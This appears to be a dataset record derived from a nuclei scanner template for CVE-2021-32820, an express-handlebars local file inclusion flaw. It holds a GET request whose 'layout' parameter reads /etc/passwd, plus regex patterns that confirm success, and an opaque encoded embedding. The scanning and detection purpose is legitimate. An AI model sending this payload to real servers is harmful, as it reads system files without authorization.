# Slot: 9c33ddf8e97bdaa7
## Domain
security/nuclei/high

## Invariant
Express-handlebars - Local File Inclusion

## Context
tags: cve2021, cve, expressjs, lfi, xxe, express_handlebars_project, node.js, vuln
cwe: CWE-94, CWE-200
provenance: nuclei-templates/http/cves/2021/CVE-2021-32820.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?layout=/etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:', 'daemon:[x*]:0:0:', 'operator:[x*]:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
8u/+9hvs9QL7+wb2+/sCCvsE9AYHCxLw9AAB+gjM/e70/Qj3BOv+BggR/gH7Awb4/PsC5QX7+QYJ/+4dCgDREQsR7/b2F+38DyES/wf7+/X47vUDCgj6Dg4H+t8dBeAJI/r0f/UM/voRCfj8EvkMAfzs/PD1//T9Dv0R+gYUEgoFFPcK+P79BAb7EPQD+fb2/wXxBfvs8xfbEvX9AAb3DA33Ahzv4vsSCvIA8xL8/P72G/ML+gPsFAD3//b5Bu74++wLCP3qCfY8FQUT2ADx8vrt7wkbA/QK+Q4M/fMJ8JUCAfn27PQP6QcXDO/0Cv4a8uwJ/vfvAAX9NAQL3AENFOkI9QcUHhsCBgHrBfT3/wrsAw8JERnv+fgA+vz//u8cGgbzHf75EgD8BQz5FhYDAfwOCPoR9QAi/f70/OwI+6f7EAD9Bxry9QX3D//6AgcH/xjpDAVFDvf+5AQLCwENFwz9CAQNAuz3BPMB8+P69Ar3DgHp+xcPCubiBgkJAxb1

## Metadata
- source: marked
- severity: high
